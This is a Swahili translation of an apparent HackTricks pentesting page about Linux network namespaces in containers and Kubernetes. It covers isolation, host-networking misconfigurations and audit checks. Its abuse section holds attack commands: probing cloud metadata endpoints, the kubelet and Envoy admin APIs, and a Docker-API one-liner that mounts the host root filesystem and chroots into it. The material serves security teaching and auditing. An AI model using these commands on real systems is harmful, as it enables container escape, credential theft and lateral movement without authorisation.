# <span class="translation-source-anchor" id="network-namespace"></span>Nafasi ya Majina ya Mtandao

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

Nafasi ya majina ya mtandao hutenga rasilimali zinazohusiana na mtandao kama vile violesura, anwani za IP, jedwali za uelekezaji, hali ya ARP/majirani, sheria za ngome, soketi, nafasi ya majina ya soketi dhahania za kikoa cha UNIX, na maudhui ya faili kama vile `/proc/net`.<sup>[[2]](#references)</sup> Hii ndiyo sababu kontena linaweza kuonekana kana kwamba lina `eth0` yake, njia zake za ndani na kifaa chake cha loopback, bila kumiliki rundo halisi la mtandao la mwenyeji.

Kwa upande wa usalama, hili ni muhimu kwa sababu utengaji wa mtandao unahusu mengi zaidi ya kufunga milango. Nafasi ya majina ya mtandao ya faragha hupunguza kile ambacho mzigo wa kazi unaweza kuona au kusanidi upya moja kwa moja. Nafasi hiyo ya majina inaposhirikiwa na mwenyeji, kontena linaweza ghafla kupata mwonekano wa wasikilizaji wa mwenyeji, huduma za ndani za mwenyeji, ncha za AF_UNIX dhahania na sehemu za udhibiti wa mtandao ambazo hazikukusudiwa kamwe kufichuliwa kwa programu.

## <span class="translation-source-anchor" id="operation"></span>Uendeshaji

Nafasi mpya ya majina ya mtandao huanza ikiwa na mazingira ya mtandao tupu au karibu tupu hadi violesura viunganishwe nayo. Kisha mifumo ya kuendesha kontena huunda au kuunganisha violesura pepe, kugawa anwani na kusanidi njia ili mzigo wa kazi upate muunganisho unaotarajiwa. Katika usanidi unaotegemea daraja, kwa kawaida hii humaanisha kontena huona kiolesura kinachounganishwa na daraja la mwenyeji kupitia veth. Katika Kubernetes, programu-jalizi za CNI hushughulikia usanidi sawa wa mtandao wa Pod.

Muundo huu unaeleza kwa nini `--network=host` au `hostNetwork: true` hubadilisha mambo kwa kiasi kikubwa. Badala ya kupata rundo la mtandao la faragha lililoandaliwa, mzigo wa kazi hujiunga na mtandao halisi wa mwenyeji.

## <span class="translation-source-anchor" id="lab"></span>Jaribio la maabara

Unaweza kuona nafasi ya majina ya mtandao iliyo karibu tupu kwa kutumia:

```bash
sudo unshare --net --fork bash
ip addr
ip route
```

Na unaweza kulinganisha kontena za kawaida na zile zinazotumia mtandao wa mwenyeji kwa kutumia:

```bash
docker run --rm debian:stable-slim sh -c 'ip addr || ifconfig'
docker run --rm --network=host debian:stable-slim sh -c 'ss -lntp | head'
```

Kontena linalotumia mtandao wa mwenyeji halina tena mwonekano wake uliotengwa wa soketi na violesura. Mabadiliko hayo pekee tayari ni muhimu, hata kabla hujauliza mchakato una uwezo gani.

## <span class="translation-source-anchor" id="runtime-usage"></span>Matumizi ya runtime

Kwa kawaida Docker na Podman huunda nafasi ya majina ya mtandao ya faragha kwa kila kontena isipokuwa zisanidiwe vinginevyo. Kwa kawaida Kubernetes hulipa kila Pod nafasi yake ya majina ya mtandao, inayoshirikiwa na kontena zilizo ndani ya Pod hiyo lakini ikitenganishwa na mwenyeji. Hiyo inamaanisha kuwa `127.0.0.1` kwa kawaida ni ya Pod nzima badala ya kontena moja: huduma inayosikiliza kwenye localhost pekee ndani ya kontena moja kwa kawaida inaweza kufikiwa na sidecar na kontena nyingine za Pod hiyo. Mifumo ya Incus/LXC pia hutoa utengaji wa kina unaotegemea nafasi za majina ya mtandao, mara nyingi ikiwa na aina nyingi zaidi za usanidi wa mitandao pepe.

Kanuni ya jumla ni kwamba mtandao wa faragha ndiyo mpaka wa kawaida wa utengaji, ilhali kutumia mtandao wa mwenyeji ni chaguo la wazi la kujiondoa kwenye mpaka huo.

## <span class="translation-source-anchor" id="misconfigurations"></span>Mipangilio Isiyo Sahihi

Usanidi usio sahihi muhimu zaidi ni kushiriki tu nafasi ya majina ya mtandao ya mwenyeji. Wakati mwingine hufanywa kwa ajili ya utendaji, ufuatiliaji wa kiwango cha chini au urahisi, lakini huondoa mojawapo ya mipaka iliyo wazi zaidi inayopatikana kwa kontena. Huduma zinazosikiliza kwenye mashine ya mwenyeji hupatikana kwa njia ya moja kwa moja zaidi, huduma zinazopatikana kupitia localhost pekee zinaweza kufikiwa, na uwezo kama vile `CAP_NET_ADMIN` au `CAP_NET_RAW` huwa hatari zaidi kwa kiasi kikubwa kwa sababu shughuli zinazowezeshwa nazo sasa hutekelezwa katika mazingira ya mtandao ya mwenyeji yenyewe.

Tatizo jingine ni kutoa uwezo mwingi unaohusiana na mtandao hata pale nafasi ya majina ya mtandao inapokuwa ya faragha. Nafasi ya majina ya faragha husaidia, lakini haifanyi soketi ghafi au udhibiti wa hali ya juu wa mtandao kuwa salama.

Katika Kubernetes, `hostNetwork: true` pia hubadilisha kiwango cha imani unachoweza kuweka katika utenganishaji wa mtandao wa kiwango cha Pod. Kubernetes inaeleza kuwa programu-jalizi nyingi za mtandao haziwezi kutofautisha ipasavyo trafiki ya Pod ya `hostNetwork` kwa ajili ya ulinganishaji wa `podSelector` / `namespaceSelector`, na kwa hiyo huitendea kama trafiki ya kawaida ya nodi.<sup>[[1]](#references)</sup> Kwa mtazamo wa mshambuliaji, hii inamaanisha kwamba mzigo wa kazi wa `hostNetwork` uliodukuliwa unapaswa mara nyingi kuchukuliwa kuwa sehemu ya kuingilia mtandao ya kiwango cha nodi badala ya Pod ya kawaida ambayo bado imewekewa vikwazo na dhana zilezile za sera kama mizigo ya kazi ya mtandao wa overlay.

## <span class="translation-source-anchor" id="abuse"></span>Matumizi Mabaya

Katika usanidi wenye utengaji dhaifu, washambuliaji wanaweza kuchunguza huduma za mwenyeji zinazosikiliza, kufikia miisho ya usimamizi iliyofungwa kwenye loopback pekee, kunasa au kuingilia trafiki kulingana na uwezo na mazingira husika, au kusanidi upya uelekezaji na hali ya ngome ikiwa `CAP_NET_ADMIN` ipo. Katika klasta, hali hii inaweza pia kurahisisha uhamaji wa pembeni na uchunguzi wa awali wa ndege ya udhibiti.

Ikiwa unashuku kuwa mtandao wa mwenyeji unatumika, anza kwa kuthibitisha kwamba violesura na huduma zinazosikiliza zinazoonekana ni za mwenyeji, badala ya mtandao wa kontena lililotengwa:

```bash
ip addr
ip route
ss -lntup | head -n 50
```

Huduma zinazopatikana kupitia loopback pekee mara nyingi ndizo ugunduzi wa kwanza unaovutia:

```bash
ss -lntp | grep '127.0.0.1'
curl -s http://127.0.0.1:2375/version 2>/dev/null
curl -sk https://127.0.0.1:2376/version 2>/dev/null
```

Soketi dhahania za UNIX ni shabaha nyingine ambayo ni rahisi kupuuzwa kwa sababu zimefungamanishwa na nafasi ya majina ya mtandao, ingawa hazionekani kama huduma za TCP/UDP zinazosikiliza na huenda zisiwepo kama njia za mfumo wa faili chini ya `/run`. Kwa hiyo, kontena iliyounganishwa na mtandao wa mwenyeji inaweza kurithi ufikiaji wa njia za udhibiti za mwenyeji pekee ambazo hazikuwahi kuunganishwa kwenye kontena kwa kutumia bind-mount:

```bash
ss -xap 2>/dev/null | head -n 50
grep -a '@' /proc/net/unix 2>/dev/null | head -n 50
```

Mfano wa kihistoria ulikuwa hitilafu ya kufichuliwa kwa soketi dhahania ya `containerd-shim`, lakini somo pana ni muhimu zaidi kuliko CVE husika: mara tu mzigo wa kazi unapojiunga na nafasi ya majina ya mtandao ya mwenyeji, huduma dhahania za AF_UNIX pia huwa sehemu ya eneo linaloweza kushambuliwa.<sup>[[3]](#references)</sup> Ikiwa soketi hizo zinaonekana kuhusiana na mazingira ya uendeshaji au usimamizi, nenda kwenye [API ya Mazingira ya Uendeshaji na Kufichuliwa kwa Daemon](../../runtime-api-and-daemon-exposure.md).

Ikiwa uwezo wa mtandao upo, jaribu kuona kama mzigo wa kazi unaweza kuchunguza au kubadilisha mrundikano wa mtandao unaoonekana:

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw'
iptables -S 2>/dev/null || nft list ruleset 2>/dev/null
ip link show
```

Kwenye kerneli za kisasa, mtandao wa mwenyeji pamoja na `CAP_NET_ADMIN` vinaweza pia kufichua njia ya pakiti zaidi ya mabadiliko rahisi ya `iptables` / `nftables`. Qdisc na vichujio vya `tc` pia vimefungamanishwa na nafasi ya majina, kwa hiyo katika nafasi ya majina ya mtandao ya mwenyeji inayoshirikiwa hutumika kwenye violesura vya mwenyeji ambavyo kontena inaweza kuona. Ikiwa `CAP_BPF` pia ipo, programu za eBPF zinazohusiana na mtandao, kama vile vipakiaji vya TC na XDP, huwa muhimu pia:<sup>[[4]](#references)</sup>

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw|cap_bpf'
for i in $(ls /sys/class/net 2>/dev/null); do
  echo "== $i =="
  tc qdisc show dev "$i" 2>/dev/null
  tc filter show dev "$i" ingress 2>/dev/null
  tc filter show dev "$i" egress 2>/dev/null
done
bpftool net 2>/dev/null
```

Hili ni muhimu kwa sababu mshambuliaji anaweza kunakili, kuelekeza upya, kudhibiti mtiririko au kudondosha trafiki katika kiwango cha kiolesura cha mwenyeji, si kubadilisha tu kanuni za ngome. Katika nafasi ya majina ya mtandao ya faragha, vitendo hivyo hubaki ndani ya mwonekano wa kontena; katika nafasi ya majina ya mwenyeji inayoshirikiwa, huathiri mwenyeji.

Katika mazingira ya klasta au wingu, matumizi ya mtandao wa mwenyeji pia yanahalalisha uchunguzi wa haraka wa ndani wa huduma za metadata na zile zilizo karibu na ndege ya udhibiti:

```bash
for u in \
  http://169.254.169.254/latest/meta-data/ \
  http://100.100.100.200/latest/meta-data/ \
  http://127.0.0.1:10250/pods; do
  curl -m 2 -s "$u" 2>/dev/null | head
done
```

Katika Kubernetes, kumbuka kwamba kudukua **kontena lolote** katika Pod yenye kontena nyingi pia hutoa ufikiaji wa huduma za localhost zinazosikilizwa na kontena ndugu na sidecar, kwa sababu Pod nzima hushiriki nafasi moja ya majina ya mtandao. Hili huwa muhimu hasa kwa service-mesh, uangalizi wa mifumo, na kontena saidizi ambazo violesura vyake vya usimamizi au utatuzi vimekusudiwa kupatikana ndani ya Pod pekee, badala ya kwenye klasta nzima:

```bash
ss -lntup | grep -E '127.0.0.1|::1'
curl -s http://127.0.0.1:15000/server_info 2>/dev/null | head
curl -s http://127.0.0.1:15000/config_dump 2>/dev/null | head
```

Chukulia kwamba “imefungwa kwenye localhost” inamaanisha **ni ya Pod pekee**, si **ya kontena pekee**. Baada ya kontena moja ndani ya Pod kuathiriwa, dhana hiyo haitumiki tena.

### <span class="translation-source-anchor" id="full-example-host-networking--local-runtime--kubelet-access"></span>Mfano Kamili: Mitandao ya Mwenyeji + Ufikiaji wa Runtime ya Ndani / Kubelet

Mitandao ya mwenyeji haitoi moja kwa moja ufikiaji wa root wa mwenyeji, lakini mara nyingi huweka wazi huduma zilizokusudiwa kufikiwa kutoka kwenye nodi yenyewe pekee. Ikiwa mojawapo ya huduma hizo imelindwa dhaifu, mitandao ya mwenyeji huwa njia ya moja kwa moja ya kupandisha viwango vya ruhusa.

API ya Docker kwenye localhost:

```bash
curl -s http://127.0.0.1:2375/version 2>/dev/null
docker -H tcp://127.0.0.1:2375 run --rm -it -v /:/mnt ubuntu chroot /mnt bash 2>/dev/null
```

Kubelet kwenye localhost:

```bash
curl -k https://127.0.0.1:10250/pods 2>/dev/null | head
curl -k https://127.0.0.1:10250/runningpods/ 2>/dev/null | head
```

Impact:

- kuathiri mwenyeji moja kwa moja ikiwa API ya runtime ya ndani imewekwa wazi bila ulinzi unaofaa
- utambuzi wa klasta au kusonga kutoka mfumo mmoja hadi mwingine ikiwa kubelet au mawakala wa ndani wanaweza kufikiwa
- kuchezea trafiki au kunyima huduma inapotumiwa pamoja na `CAP_NET_ADMIN`

## <span class="translation-source-anchor" id="checks"></span>Ukaguzi

Lengo la ukaguzi huu ni kubaini ikiwa mchakato una mrundikano wa mtandao wa faragha, ni njia na wasikilizaji gani wanaoonekana, na ikiwa mwonekano wa mtandao tayari unafanana na wa mwenyeji kabla hata hujajaribu uwezo.

```bash
readlink /proc/self/ns/net   # Current network namespace identifier
readlink /proc/1/ns/net      # Compare with PID 1 in the current container / pod
lsns -t net 2>/dev/null      # Reachable network namespaces from this view
ip netns identify $$ 2>/dev/null
ip addr                      # Visible interfaces and addresses
ip route                     # Routing table
ss -lntup                    # Listening TCP/UDP sockets with process info
ss -xap                      # UNIX sockets, including abstract namespace entries
grep -a '@' /proc/net/unix   # Quick view of abstract AF_UNIX sockets in this netns
```

Mambo ya kuzingatia hapa:

- Ikiwa `/proc/self/ns/net` na `/proc/1/ns/net` tayari vinaonekana kama vya mwenyeji, huenda kontena linatumia pamoja na mwenyeji nafasi yake ya majina ya mtandao, au nafasi nyingine ya majina isiyo ya faragha.
- `lsns -t net` na `ip netns identify` ni muhimu wakati shell tayari iko ndani ya nafasi ya majina iliyopewa jina au inayodumu, na unapotaka kuihusisha na vitu vya `/run/netns` kutoka upande wa mwenyeji.
- `ss -lntup` ni muhimu hasa kwa sababu huonyesha wasikilizaji wa loopback pekee na sehemu za mwisho za usimamizi za ndani. `ss -xap` na `/proc/net/unix` huongeza mwonekano wa soketi dhahania ambao ukaguzi wa kawaida wa soketi za mfumo wa faili hauoni.
- Njia, majina ya violesura, muktadha wa ngome ya moto, hali ya `tc`, na viambatisho vya eBPF huwa muhimu zaidi ikiwa kuna `CAP_NET_ADMIN`, `CAP_NET_RAW`, au `CAP_BPF`.
- Katika Kubernetes, kushindwa kutatua jina la huduma kutoka kwenye Pod ya `hostNetwork` kunaweza kumaanisha tu kwamba Pod haitumii `dnsPolicy: ClusterFirstWithHostNet`, wala si kwamba huduma haipo.
- Katika Pod zenye kontena nyingi, wasikilizaji wa localhost hutumia nafasi ya majina ya mtandao ya Pod nzima. Kwa hiyo, kagua kontena saidizi na kontena zingine zilizo kwenye Pod kabla ya kudhani kwamba port inayosikiliza loopback pekee haiwezi kufikiwa kutoka kwenye kontena lililoathiriwa.

Unapokagua kontena, tathmini kila mara nafasi ya majina ya mtandao pamoja na seti ya uwezo. Mitandao ya mwenyeji pamoja na uwezo mkubwa wa mtandao ni hali tofauti kabisa na mitandao ya bridge pamoja na seti finyu ya uwezo chaguomsingi.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Sera ya Mtandao ya Kubernetes na tahadhari za `hostNetwork`](https://kubernetes.io/docs/concepts/services-networking/network-policies/)
- [2] [Linux `network_namespaces(7)` na utengaji wa soketi dhahania za UNIX](https://man7.org/linux/man-pages/man7/network_namespaces.7.html)
- [3] [Ilani ya usalama ya containerd: soketi dhahania za kikoa cha Unix zilizo wazi kwa makontena ya mtandao wa mwenyeji](https://github.com/containerd/containerd/security/advisories/GHSA-36xw-fx78-c5r4)
- [4] [Mahitaji ya tokeni na uwezo wa eBPF kwa programu za eBPF zinazohusiana na mtandao](https://docs.ebpf.io/linux/concepts/token/)

{{#include ../../../../../banners/hacktricks-training.md}}
